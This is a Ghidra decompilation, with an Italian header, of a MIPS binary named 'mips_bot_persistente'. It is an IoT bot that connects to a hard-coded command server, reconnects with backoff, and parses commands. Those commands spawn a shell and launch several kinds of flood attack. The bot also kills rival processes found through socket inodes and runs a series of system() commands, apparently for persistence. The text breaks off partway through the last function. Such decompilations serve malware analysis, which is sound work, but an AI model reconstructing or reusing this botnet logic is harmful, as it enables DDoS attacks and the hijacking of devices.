/*
 * Decompilato con Ghidra 11.4.3
 * Programma: mips_bot_persistente
 * Architettura: MIPS:BE:32:default
 * Filtro funzioni: .*
 */

// ---- FUN_00400120 @ 00400120 ----

void FUN_00400120(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined4 *puVar3;
  code *pcVar4;
  
  puVar2 = PTR_00468b4c;
  puVar1 = PTR_00468b48;
  if (PTR_00468b48[-0x6be0] == '\0') {
    puVar3 = *(undefined4 **)(PTR_00468b4c + 0x4120);
    pcVar4 = (code *)*puVar3;
    while (pcVar4 != (code *)0x0) {
      *(undefined4 **)(puVar2 + 0x4120) = puVar3 + 1;
      (*pcVar4)();
      puVar3 = *(undefined4 **)(puVar2 + 0x4120);
      pcVar4 = (code *)*puVar3;
    }
    if (PTR_0046911c != (undefined *)0x0) {
      (*(code *)PTR_0046911c)(PTR_LAB_00468b50 + 0x3240);
    }
    puVar1[-0x6be0] = 1;
  }
  return;
}

// ---- FUN_004001dc @ 004001dc ----

void FUN_004001dc(void)

{
  if (PTR_00468d50 != (undefined *)0x0) {
    (*(code *)PTR_00468d50)(PTR_LAB_00468b50 + 0x3240,PTR_00468b48 + -0x6bdc);
  }
  if ((*(int *)(PTR_00468b4c + 0x4014) != 0) && (PTR_00468d74 != (undefined *)0x0)) {
    (*(code *)PTR_00468d74)(PTR_00468b4c + 0x4014);
    return;
  }
  return;
}

// ---- entry @ 00400260 ----

void processEntry entry(undefined4 param_1,undefined4 param_2)

{
  undefined1 auStack_20 [16];
  undefined *local_10;
  undefined4 local_c;
  undefined1 *local_8;
  
  local_8 = auStack_20;
  local_10 = PTR_LAB_00468f28;
  local_c = param_1;
  (*(code *)PTR_FUN_00468fec)(PTR_FUN_00468fc4,param_2,&stack0x00000004,PTR_LAB_004691a4);
  do {
  } while( true );
}

// ---- FUN_004002d0 @ 004002d0 ----

void FUN_004002d0(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar2 = PTR_00468b4c;
  if (*(int *)(PTR_00468b4c + 0x4124) != -1) {
    (*(code *)PTR_FUN_00468d4c)(*(int *)(PTR_00468b4c + 0x4124));
  }
  puVar1 = PTR_00468b48;
  *(undefined4 *)(puVar2 + 0x4124) = 0xffffffff;
  *(undefined4 *)(puVar1 + -0x6bc0) = 0;
  (*(code *)PTR_FUN_004692c4)(200000);
  return;
}

// ---- FUN_00400344 @ 00400344 ----

void FUN_00400344(void)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_FUN_00469028)();
  if (iVar1 < 0) goto LAB_004003dc;
  if (iVar1 == 0) goto LAB_00400390;
  do {
    uVar2 = 0;
    while( true ) {
      (*(code *)PTR_FUN_00468e3c)(uVar2);
LAB_00400390:
      (*(code *)PTR_FUN_00468d94)();
      (*(code *)PTR_FUN_004690a8)(1,1);
      iVar1 = (*(code *)PTR_FUN_00469028)();
      if (-1 < iVar1) break;
LAB_004003dc:
      uVar2 = 1;
    }
  } while (iVar1 != 0);
  (*(code *)PTR_FUN_00469110)(PTR_LAB_00468b50 + 0x117c);
  (*(code *)PTR_FUN_00468d4c)(0);
  (*(code *)PTR_FUN_00468d4c)(1);
  (*(code *)PTR_FUN_00468d4c)(2);
  (*(code *)PTR_FUN_00468dd8)(PTR_LAB_00468b50 + 0xf24,2);
  (*(code *)PTR_FUN_00468f38)(0);
  (*(code *)PTR_FUN_00468f38)(0);
  return;
}

// ---- FUN_00400498 @ 00400498 ----
void FUN_00400498(int param_1,int param_2)

{
  char cVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint *puVar8;
  int iVar9;
  int *piVar10;
  undefined1 *puVar11;
  char *pcVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  undefined4 uVar17;
  char *pcVar18;
  int iVar19;
  undefined *puVar20;
  code *pcVar21;
  code *pcVar22;
  undefined4 local_1390;
  int local_138c;
  int local_1388 [3];
  undefined1 auStack_137c [64];
  short local_133c;
  undefined4 local_1338;
  ushort local_1334;
  uint local_132c [32];
  uint auStack_12ac [32];
  uint auStack_122c [127];
  undefined1 local_102d;
  undefined4 local_102c;
  undefined4 local_1028;
  undefined4 local_1024;
  
  if ((param_1 < 2) ||
     (iVar5 = (*(code *)PTR_FUN_00468f50)(*(undefined4 *)(param_2 + 4),PTR_LAB_00468b50 + 0x830),
     iVar5 != 0)) {
    (*(code *)PTR_FUN_004690a8)(0xd,1);
    (*(code *)PTR_FUN_004690a8)(0x12,1);
    (*(code *)PTR_FUN_004693c4)();
  }
  else {
    (*(code *)PTR_FUN_004690a8)(0xd,1);
    (*(code *)PTR_FUN_004690a8)(0x12,1);
  }
  puVar3 = PTR_00468b4c;
  iVar5 = (*(code *)PTR_FUN_00468dd8)(PTR_LAB_00468b50 + 0x838,0x102,0x180);
  *(int *)(puVar3 + 0x412c) = iVar5;
  if (iVar5 == -1) {
    iVar5 = (*(code *)PTR_FUN_00468dd8)(PTR_LAB_00468b50 + 0x834,0x102,0x180);
    *(int *)(puVar3 + 0x412c) = iVar5;
    if (iVar5 == -1) goto LAB_00400608;
  }
  (*(code *)PTR_FUN_00468fc8)(&local_102c,0,0x24);
  local_102c = 0x10000;
  local_1028 = 0;
  local_1024 = 0;
  iVar5 = (*(code *)PTR_FUN_00468d68)(*(undefined4 *)(puVar3 + 0x412c),6,&local_102c);
  if (iVar5 == -1) {
    (*(code *)PTR_FUN_00468d4c)(*(undefined4 *)(puVar3 + 0x412c));
    pcVar21 = (code *)PTR_FUN_00468e3c;
    *(undefined4 *)(puVar3 + 0x412c) = 0xffffffff;
    goto LAB_00401314;
  }
LAB_00400608:
  iVar5 = (*(code *)PTR_FUN_004693b0)(5,&local_102c);
  if (iVar5 == 0) {
    local_102c = local_1028;
    (*(code *)PTR_FUN_00469160)(5,&local_102c);
  }
  (*(code *)PTR_thunk_FUN_00401a28_00469058)();
  uVar6 = (*(code *)PTR_FUN_00468f98)(0);
  uVar7 = (*(code *)PTR_FUN_004692b8)();
  (*(code *)PTR_FUN_00468fb4)(uVar6 ^ uVar7);
LAB_004006a4:
  puVar8 = local_132c;
  do {
    do {
      puVar3 = PTR_00468b4c;
      *puVar8 = 0;
      puVar8 = puVar8 + 1;
    } while (puVar8 != auStack_12ac);
    do {
      *puVar8 = 0;
      puVar8 = puVar8 + 1;
    } while (puVar8 != auStack_122c);
    uVar6 = *(uint *)(PTR_00468b4c + 0x4124);
    if (uVar6 == 0xffffffff) {
      iVar5 = (*(code *)PTR_FUN_004690c8)(PTR_LAB_00468b50 + 0x848);
      puVar4 = PTR_FUN_0046921c;
      puVar20 = PTR_00468b4c;
      puVar2 = PTR_00468b48;
      if (iVar5 == 0) {
        (*(code *)PTR_FUN_00469250)(*(undefined4 *)(PTR_00468b4c + 0x4128));
        iVar5 = *(int *)(puVar20 + 0x4128);
        *(int *)(puVar20 + 0x4128) = iVar5 << 1;
        if (0x3c < iVar5 << 1) {
          *(undefined4 *)(puVar20 + 0x4128) = 0x3c;
        }
LAB_004008fc:
        uVar6 = *(uint *)(PTR_00468b4c + 0x4124);
        if (uVar6 != 0xffffffff) goto LAB_00400914;
      }
      else {
        puVar20 = PTR_00468b48 + -0x6b38;
        *(undefined2 *)(PTR_00468b48 + -0x6b38) = 2;
        *(int *)(puVar2 + -0x6b34) = iVar5;
        *(undefined2 *)(puVar2 + -0x6b36) = 0xdd6c;
        iVar5 = (*(code *)puVar4)(2,2,0);
        *(int *)(puVar3 + 0x4124) = iVar5;
        if (iVar5 != -1) {
          local_1028 = *(undefined4 *)(PTR_LAB_00468b50 + 0x988);
          local_102c = *(undefined4 *)(PTR_LAB_00468b50 + 0x984);
          (*(code *)PTR_FUN_004690f8)(iVar5,0xffff,0x1006,&local_102c,8);
          (*(code *)PTR_FUN_004690f8)(*(undefined4 *)(puVar3 + 0x4124),0xffff,0x1005,&local_102c,8);
          local_1390 = 1;
          (*(code *)PTR_FUN_004690f8)(*(undefined4 *)(puVar3 + 0x4124),0xffff,8,&local_1390,4);
          (*(code *)PTR_FUN_004690f8)(*(undefined4 *)(puVar3 + 0x4124),6,1,&local_1390,4);
          local_1390 = 0x1e;
          (*(code *)PTR_FUN_004690f8)(*(undefined4 *)(puVar3 + 0x4124),6,4,&local_1390,4);
          local_1390 = 10;
          (*(code *)PTR_FUN_004690f8)(*(undefined4 *)(puVar3 + 0x4124),6,5,&local_1390,4);
          local_1390 = 3;
          (*(code *)PTR_FUN_004690f8)(*(undefined4 *)(puVar3 + 0x4124),6,6,&local_1390,4);
          uVar17 = *(undefined4 *)(puVar3 + 0x4124);
          uVar6 = (*(code *)PTR_FUN_00468d68)(uVar17,3,0);
          (*(code *)PTR_FUN_00468d68)(uVar17,4,uVar6 | 0x80);
          puVar2 = PTR_FUN_00469374;
          uVar17 = *(undefined4 *)(puVar3 + 0x4124);
          *(undefined4 *)(PTR_00468b48 + -0x6bc0) = 1;
          (*(code *)puVar2)(uVar17,puVar20,0x10);
          goto LAB_004008fc;
        }
      }
LAB_00400970:
      uVar17 = *(undefined4 *)(PTR_00468b4c + 0x4128);
LAB_00400b10:
      (*(code *)PTR_FUN_00469250)(uVar17);
      goto LAB_004006a4;
    }
LAB_00400914:
    uVar7 = uVar6 >> 5;
    if (*(int *)(PTR_00468b48 + -0x6bc0) == 0) {
      local_132c[uVar7] = local_132c[uVar7] | 1 << (uVar6 & 0x1f);
    }
    else {
      auStack_12ac[uVar7] = auStack_12ac[uVar7] | 1 << (uVar6 & 0x1f);
    }
    if ((int)uVar6 < 0) goto LAB_00400970;
    local_1388[1] = 10;
    local_1388[2] = 0;
    iVar5 = (*(code *)PTR_FUN_00469218)(uVar6 + 1,local_132c,auStack_12ac,0,local_1388 + 1);
    puVar3 = PTR_00468b4c;
    if (iVar5 == -1) goto LAB_004006a4;
    if (iVar5 == 0) {
      iVar5 = *(int *)(PTR_00468b4c + 0x4124);
      if ((((iVar5 != -1) && (*(int *)(PTR_00468b48 + -0x6bc0) == 0)) &&
          (uVar6 = *(uint *)(PTR_00468b48 + -0x6bbc), *(uint *)(PTR_00468b48 + -0x6bbc) = uVar6 + 1,
          (uVar6 & 3) == 0)) &&
         (iVar5 = (*(code *)PTR_FUN_004691cc)(iVar5,PTR_LAB_00468b50 + 0x858,5,0x4000), iVar5 == -1)
         ) goto LAB_00400d64;
      goto LAB_004006a4;
    }
    if (*(int *)(PTR_00468b48 + -0x6bc0) != 0) {
      uVar6 = *(uint *)(PTR_00468b4c + 0x4124);
      if (uVar6 != 0xffffffff) {
        uVar7 = auStack_12ac[uVar6 >> 5];
        *(undefined4 *)(PTR_00468b48 + -0x6bc0) = 0;
        if (((int)uVar7 >> (uVar6 & 0x1f) & 1U) == 0) goto LAB_00400d64;
        local_1390 = 4;
        local_138c = 0;
        (*(code *)PTR_FUN_00468eac)(uVar6,0xffff,0x1007,&local_138c,&local_1390);
        puVar4 = PTR_FUN_00469320;
        puVar20 = PTR_LAB_00468b50;
        puVar2 = PTR_00468b4c;
        if (local_138c == 0) {
          *(undefined4 *)(PTR_00468b4c + 0x4128) = 5;
          iVar5 = (*(code *)puVar4)(&local_102c,0x40,puVar20 + 0x860,puVar20 + 0x864);
          if ((0 < iVar5) &&
             (iVar9 = (*(code *)PTR_FUN_004691cc)
                                (*(undefined4 *)(puVar3 + 0x4124),&local_102c,iVar5,0x4000),
             iVar9 == iVar5)) {
            iVar5 = (*(code *)PTR_FUN_00469398)(0x54);
            if (iVar5 < 1) {
              iVar5 = 1;
            }
            iVar9 = (*(code *)PTR_FUN_00468fd0)(PTR_LAB_00468b50 + 0x86c,PTR_LAB_00468b50 + 0x87c);
            local_1388[0] = 0;
            if (iVar9 == 0) {
              iVar9 = 0;
            }
            else {
              do {
                iVar13 = (*(code *)PTR_FUN_004692b4)(auStack_122c,0x80,iVar9);
                if (iVar13 == 0) goto LAB_00400c2c;
                iVar13 = (*(code *)PTR_FUN_0046908c)(auStack_122c,PTR_LAB_00468b50 + 0x880,9);
              } while (iVar13 != 0);
              (*(code *)PTR_FUN_00469024)(auStack_122c,PTR_LAB_00468b50 + 0x88c,local_1388);
LAB_00400c2c:
              (*(code *)PTR_FUN_00468fac)(iVar9);
              iVar9 = local_1388[0];
              if (local_1388[0] < 0) {
                iVar9 = local_1388[0] + 0x3ff;
              }
              iVar9 = iVar9 >> 10;
            }
            iVar5 = (*(code *)PTR_FUN_00469320)
                              (auStack_137c,0x40,PTR_LAB_00468b50 + 0x89c,iVar5,iVar9);
            if (0 < iVar5) {
              (*(code *)PTR_FUN_004691cc)
                        (*(undefined4 *)(PTR_00468b4c + 0x4124),auStack_137c,iVar5,0x4000);
            }
            goto LAB_00400ca4;
          }
          goto LAB_00400d64;
        }
        (*(code *)PTR_FUN_00468d4c)(*(undefined4 *)(puVar3 + 0x4124));
        iVar5 = *(int *)(puVar2 + 0x4128);
        *(undefined4 *)(puVar3 + 0x4124) = 0xffffffff;
        *(int *)(puVar2 + 0x4128) = iVar5 << 1;
        if (0x3c < iVar5 << 1) {
          *(undefined4 *)(puVar2 + 0x4128) = 0x3c;
        }
        uVar17 = *(undefined4 *)(puVar2 + 0x4128);
        goto LAB_00400b10;
      }
      goto LAB_004006a4;
    }
LAB_00400ca4:
    uVar6 = *(uint *)(PTR_00468b4c + 0x4124);
    if (((uVar6 == 0xffffffff) || (*(int *)(PTR_00468b48 + -0x6bc0) != 0)) ||
       (((int)local_132c[uVar6 >> 5] >> (uVar6 & 0x1f) & 1U) == 0)) goto LAB_004006a4;
    pcVar12 = (char *)&local_102c;
    piVar10 = (int *)(*(code *)PTR_FUN_00468e48)();
    puVar3 = PTR_FUN_00469378;
    *piVar10 = 0;
    iVar5 = (*(code *)puVar3)(uVar6,pcVar12,0xfff,0x4000);
    if (iVar5 == -1) {
      if ((*piVar10 != 0xb) && (*piVar10 != 4)) {
LAB_00400d64:
        (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x2d0))();
      }
      goto LAB_004006a4;
    }
    if (iVar5 == 0) goto LAB_00400d64;
    *(undefined1 *)((int)&local_102c + iVar5) = 0;
    do {
      puVar8 = local_132c;
      if (*pcVar12 == '\0') break;
      puVar11 = (undefined1 *)(*(code *)PTR_FUN_00468da8)(pcVar12,10);
      if (puVar11 != (undefined1 *)0x0) {
        *puVar11 = 0;
      }
      do {
        while (pcVar18 = pcVar12, *pcVar18 == '\r') {
          pcVar12 = pcVar18 + 1;
        }
        pcVar12 = pcVar18 + 1;
      } while (*pcVar18 == ' ');
      iVar5 = (*(code *)PTR_FUN_00468de0)(pcVar18);
      pcVar12 = pcVar18 + iVar5;
      while ((pcVar12 = pcVar12 + -1, pcVar18 < pcVar12 &&
             (((cVar1 = *pcVar12, cVar1 == '\r' || (cVar1 == '\n')) || (cVar1 == ' '))))) {
        *pcVar12 = '\0';
      }
      if (*pcVar18 != '\0') {
        iVar5 = (*(code *)PTR_FUN_0046908c)(pcVar18,PTR_LAB_00468b50 + 0x8a8,4);
        if (iVar5 == 0) {
          (*(code *)PTR_FUN_004691cc)
                    (*(undefined4 *)(PTR_00468b4c + 0x4124),PTR_LAB_00468b50 + 0x858,5,0x4000);
        }
        else {
          iVar5 = (*(code *)PTR_FUN_0046908c)(pcVar18,PTR_LAB_00468b50 + 0x8b0,7);
          pcVar12 = pcVar18 + 7;
          if (iVar5 == 0) {
            do {
              pcVar18 = pcVar12;
              pcVar12 = pcVar18 + 1;
            } while (*pcVar18 == ' ');
            if (*pcVar18 != '\0') {
              (*(code *)PTR_FUN_00469320)
                        (auStack_122c,0x200,PTR_LAB_00468b50 + 0x8b8,pcVar18,pcVar18);
              iVar5 = (*(code *)PTR_FUN_00469028)();
              if (iVar5 != 0) goto LAB_00400f60;
              (*(code *)PTR_FUN_00468d94)();
              (*(code *)PTR_FUN_0046929c)
                        (PTR_LAB_00468b50 + 0x934,PTR_LAB_00468b50 + 0x93c,PTR_LAB_00468b50 + 0x940,
                         auStack_122c,0);
              uVar17 = 1;
              pcVar21 = (code *)PTR_FUN_00468e08;
              do {
                (*pcVar21)(uVar17);
LAB_00400f60:
                pcVar21 = (code *)PTR_FUN_00468e08;
                if (*(int *)(PTR_00468b4c + 0x412c) != -1) {
                  (*(code *)PTR_FUN_00468d4c)();
                  pcVar21 = (code *)PTR_FUN_00468e08;
                }
LAB_00401314:
                uVar17 = 0;
              } while( true );
            }
          }
          else {
            iVar5 = (*(code *)PTR_FUN_0046908c)(pcVar18,PTR_LAB_00468b50 + 0x944,9);
            if (iVar5 != 0) {
              (*(code *)PTR_FUN_0046907c)(auStack_122c,pcVar18,0x1ff);
              puVar3 = PTR_LAB_00468b50;
              local_102d = 0;
              iVar5 = (*(code *)PTR_FUN_00469040)(auStack_122c,PTR_LAB_00468b50 + 0x950);
              iVar9 = (*(code *)PTR_FUN_00469040)(0,puVar3 + 0x950);
              iVar13 = (*(code *)PTR_FUN_00469040)(0,puVar3 + 0x950);
              iVar14 = (*(code *)PTR_FUN_00469040)(0,puVar3 + 0x950);
              iVar15 = (*(code *)PTR_FUN_00469040)(0,PTR_LAB_00468b50 + 0x954);
              if (((iVar5 != 0) && (iVar9 != 0)) && ((iVar13 != 0 && (iVar19 = 0, iVar14 != 0)))) {
                piVar10 = (int *)(PTR_00468b48 + -0x6bb8);
                do {
                  if (*piVar10 == 0) {
LAB_004010d0:
                    if ((iVar19 != -1) && (iVar16 = (*(code *)PTR_FUN_00469028)(), iVar16 != -1)) {
                      if (iVar16 < 1) {
                        (*(code *)PTR_FUN_00468d94)();
                        (*(code *)PTR_FUN_004690a8)(1,1);
                        if (*(int *)(PTR_00468b4c + 0x4124) != -1) {
                          (*(code *)PTR_FUN_00468d4c)();
                        }
                        (*(code *)PTR_FUN_004692d4)(0,0,0xfffffffb);
                        (*(code *)PTR_FUN_00468fc8)(auStack_137c,0,0x50);
                        (*(code *)PTR_FUN_0046907c)(auStack_137c,iVar9,0x3f);
                        local_133c = (*(code *)PTR_FUN_00468e14)(iVar13);
                        local_1338 = (*(code *)PTR_FUN_00468e14)(iVar14);
                        local_1334 = 0x400;
                        if (iVar15 != 0) {
                          local_1334 = (*(code *)PTR_FUN_00468e14)(iVar15);
                        }
                        iVar9 = (*(code *)PTR_FUN_00468f50)(iVar5,PTR_LAB_00468b50 + 0x958);
                        if (iVar9 == 0) {
                          if (local_133c == 0) {
                            local_133c = 0x50;
                          }
                          pcVar22 = (code *)PTR_FUN_00468e7c;
                          if ((local_1334 < 0x40) || (0x5c0 < local_1334)) {
                            local_1334 = 0x5c0;
                          }
                        }
                        else {
                          iVar9 = (*(code *)PTR_FUN_00468f50)(iVar5,PTR_LAB_00468b50 + 0x964);
                          pcVar22 = (code *)PTR_FUN_00468e88;
                          if (((iVar9 != 0) &&
                              (iVar9 = (*(code *)PTR_FUN_00468f50)(iVar5,PTR_LAB_00468b50 + 0x970),
                              pcVar22 = (code *)PTR_FUN_004693c0, iVar9 != 0)) &&
                             (iVar5 = (*(code *)PTR_FUN_00468f50)(iVar5,PTR_LAB_00468b50 + 0x978),
                             pcVar22 = (code *)PTR_FUN_00468f70, pcVar21 = (code *)PTR_FUN_00468e08,
                             iVar5 != 0)) goto LAB_00401314;
                        }
                        (*pcVar22)(auStack_137c);
                        pcVar21 = (code *)PTR_FUN_00468e08;
                        goto LAB_00401314;
                      }
                      *(int *)(PTR_00468b48 + iVar19 * 4 + -0x6bb8) = iVar16;
                    }
                    break;
                  }
                  iVar16 = (*(code *)PTR_FUN_00469148)(*piVar10,0);
                  if (iVar16 == -1) {
                    *(undefined4 *)(PTR_00468b48 + iVar19 * 4 + -0x6bb8) = 0;
                    goto LAB_004010d0;
                  }
                  iVar19 = iVar19 + 1;
                  piVar10 = piVar10 + 1;
                } while (iVar19 != 0x20);
              }
            }
          }
        }
      }
      puVar8 = local_132c;
      if (puVar11 == (undefined1 *)0x0) goto LAB_004006a4;
      pcVar12 = puVar11 + 1;
    } while (pcVar12 != (char *)0x0);
  } while( true );
}

// ---- FUN_00401378 @ 00401378 ----

undefined4 FUN_00401378(undefined4 param_1)

{
  int iVar1;
  undefined4 local_10 [2];
  
  iVar1 = (*(code *)PTR_FUN_00468fe0)(param_1,local_10);
  if (iVar1 == 0) {
    iVar1 = (*(code *)PTR_FUN_00468f30)(param_1);
    if ((iVar1 == 0) || ((undefined4 *)**(int **)(iVar1 + 0x10) == (undefined4 *)0x0)) {
      local_10[0] = 0;
    }
    else {
      local_10[0] = *(undefined4 *)**(int **)(iVar1 + 0x10);
    }
  }
  return local_10[0];
}

// ---- FUN_00401410 @ 00401410 ----

undefined4 FUN_00401410(char *param_1)

{
  int iVar1;
  int *piVar2;
  
  if ((param_1 != (char *)0x0) && (*param_1 != '\0')) {
    if ((PTR_00468b48[-0x6b24] != '\0') &&
       (iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_00468b48 + -0x6b24), iVar1 != 0)) {
      return 1;
    }
    iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_00468b4c + 0x4240);
    if (((((iVar1 == 0) &&
          (iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x990), iVar1 == 0)) &&
         (iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x98c), iVar1 == 0)) &&
        ((iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x994), iVar1 == 0 &&
         (iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x9a0), iVar1 == 0)))) &&
       ((iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x9a8), iVar1 == 0 &&
        (iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x9b0), iVar1 == 0)))) {
      iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x9b8);
      piVar2 = (int *)PTR_PTR_00469330;
      if ((iVar1 != 0) &&
         (iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,PTR_LAB_00468b50 + 0x9c4),
         piVar2 = (int *)PTR_PTR_00469330, iVar1 != 0)) {
        return 1;
      }
      do {
        iVar1 = *piVar2;
        piVar2 = piVar2 + 1;
        if (iVar1 == 0) {
          return 0;
        }
        iVar1 = (*(code *)PTR_FUN_004690b8)(param_1,iVar1);
      } while (iVar1 == 0);
    }
  }
  return 1;
}

// ---- FUN_00401600 @ 00401600 ----

void FUN_00401600(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int local_430;
  int local_42c;
  int local_428;
  undefined1 auStack_424 [64];
  undefined1 auStack_3e4 [64];
  undefined1 auStack_3a4 [64];
  undefined1 auStack_364 [256];
  undefined1 auStack_264 [256];
  undefined1 auStack_164 [324];
  
  iVar1 = (*(code *)PTR_FUN_00468fd0)(PTR_LAB_00468b50 + 0x9cc,PTR_LAB_00468b50 + 0x87c);
  if (iVar1 != 0) {
    (*(code *)PTR_FUN_004692b4)(auStack_364,0x100,iVar1);
    while( true ) {
      iVar5 = (*(code *)PTR_FUN_004692b4)(auStack_364,0x100,iVar1);
      if (iVar5 == 0) break;
      iVar5 = (*(code *)PTR_FUN_00469024)
                        (auStack_364,PTR_LAB_00468b50 + 0x9dc,&local_430,&local_42c);
      if ((((iVar5 == 2) && (local_430 != 0x16)) && (local_430 != 0xdd6c)) &&
         ((local_42c != 0 &&
          (iVar5 = (*(code *)PTR_FUN_00468f90)(PTR_LAB_00468b50 + 0xa08), iVar5 != 0)))) {
        while (iVar4 = (*(code *)PTR_FUN_0046920c)(iVar5), iVar4 != 0) {
          if ((((byte)(*(char *)(iVar4 + 0xb) - 0x30U) < 10) &&
              (iVar4 = (*(code *)PTR_FUN_00468e14)(iVar4 + 0xb), 1 < iVar4)) &&
             ((iVar2 = (*(code *)PTR_FUN_004692b8)(), iVar4 != iVar2 &&
              ((iVar2 = (*(code *)PTR_FUN_00468fa0)(), iVar4 != iVar2 &&
               (iVar4 != *(int *)(PTR_00468b48 + -0x6b28))))))) {
            (*(code *)PTR_FUN_00469320)(auStack_3e4,0x40,PTR_LAB_00468b50 + 0xa10,iVar4);
            iVar2 = (*(code *)PTR_FUN_00468f90)(auStack_3e4);
            if (iVar2 != 0) {
              while( true ) {
                iVar3 = (*(code *)PTR_FUN_0046920c)(iVar2);
                if (iVar3 == 0) break;
                (*(code *)PTR_FUN_00469320)
                          (auStack_164,0x140,PTR_LAB_00468b50 + 0xa1c,auStack_3e4,iVar3 + 0xb);
                iVar3 = (*(code *)PTR_FUN_00469290)(auStack_164,auStack_3a4,0x3f);
                if (0 < iVar3) {
                  auStack_3a4[iVar3] = 0;
                  iVar3 = (*(code *)PTR_FUN_00469024)
                                    (auStack_3a4,PTR_LAB_00468b50 + 0xa24,&local_428);
                  if (iVar3 == 1) {
                    if (local_428 == local_42c) {
                      (*(code *)PTR_FUN_00469320)(auStack_424,0x40,PTR_LAB_00468b50 + 0xa30,iVar4);
                      iVar3 = (*(code *)PTR_FUN_00469290)(auStack_424,auStack_264,0xff);
                      if (0 < iVar3) {
                        auStack_264[iVar3] = 0;
                        iVar3 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x1410))(auStack_264);
                        if (iVar3 == 0) {
                          (*(code *)PTR_FUN_00469148)(iVar4,9);
                        }
                      }
                    }
                  }
                }
              }
              (*(code *)PTR_FUN_00468d84)(iVar2);
            }
          }
        }
        (*(code *)PTR_FUN_00468d84)(iVar5);
      }
    }
    (*(code *)PTR_FUN_00468fac)(iVar1);
  }
  return;
}

// ---- FUN_00401998 @ 00401998 ----

void FUN_00401998(void)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  undefined4 local_58 [20];
  
  puVar6 = local_58;
  puVar5 = (undefined4 *)(PTR_00468b4c + 0x405c);
  do {
    uVar1 = *puVar5;
    uVar2 = puVar5[1];
    uVar3 = puVar5[2];
    uVar4 = puVar5[3];
    puVar5 = puVar5 + 4;
    *puVar6 = uVar1;
    puVar6[1] = uVar2;
    puVar6[2] = uVar3;
    puVar6[3] = uVar4;
    puVar6 = puVar6 + 4;
  } while (puVar5 != (undefined4 *)(PTR_00468b4c + 0x40ac));
  puVar5 = local_58;
  do {
    (*(code *)PTR_FUN_004691c0)(*puVar5,0);
    puVar5 = puVar5 + 1;
  } while (puVar5 != (undefined4 *)&stack0xfffffff8);
  return;
}

// ---- FUN_00401a28 @ 00401a28 ----

void FUN_00401a28(void)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int *piVar8;
  int *piVar9;
  undefined *puVar10;
  char *pcVar11;
  int *piVar12;
  int local_1298 [16];
  undefined1 auStack_1258 [64];
  char local_1218 [256];
  undefined1 auStack_1118 [256];
  undefined1 auStack_1018 [4096];
  
  puVar1 = PTR_00468b48;
  iVar2 = (*(code *)PTR_FUN_00469290)(PTR_LAB_00468b50 + 0xa40,PTR_00468b48 + -0x6b24,0xff);
  if (iVar2 < 1) {
    puVar1[-0x6b24] = 0;
  }
  else {
    puVar1[iVar2 + -0x6b24] = 0;
  }
  uVar3 = (*(code *)PTR_FUN_004692b8)();
  puVar1 = PTR_FUN_00469028;
  *(undefined4 *)(PTR_00468b48 + -0x6b28) = uVar3;
  iVar2 = (*(code *)puVar1)();
  puVar1 = PTR_00468b48;
  if (iVar2 != 0) {
    return;
  }
  (*(code *)PTR_FUN_00468d94)();
  piVar8 = local_1298;
  (*(code *)PTR_FUN_004690fc)();
  (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x1600))();
  (*(code *)PTR_FUN_00469268)(PTR_LAB_00468b50 + 0xa50);
  (*(code *)PTR_FUN_00469268)(PTR_LAB_00468b50 + 0xa80);
  puVar10 = PTR_00468b4c + 0x4240;
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xa9c,puVar1 + -0x6b24,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xabc,puVar1 + -0x6b24,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xadc,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xb0c,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xb30,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xb54,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xc40,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xc88,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xce8,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
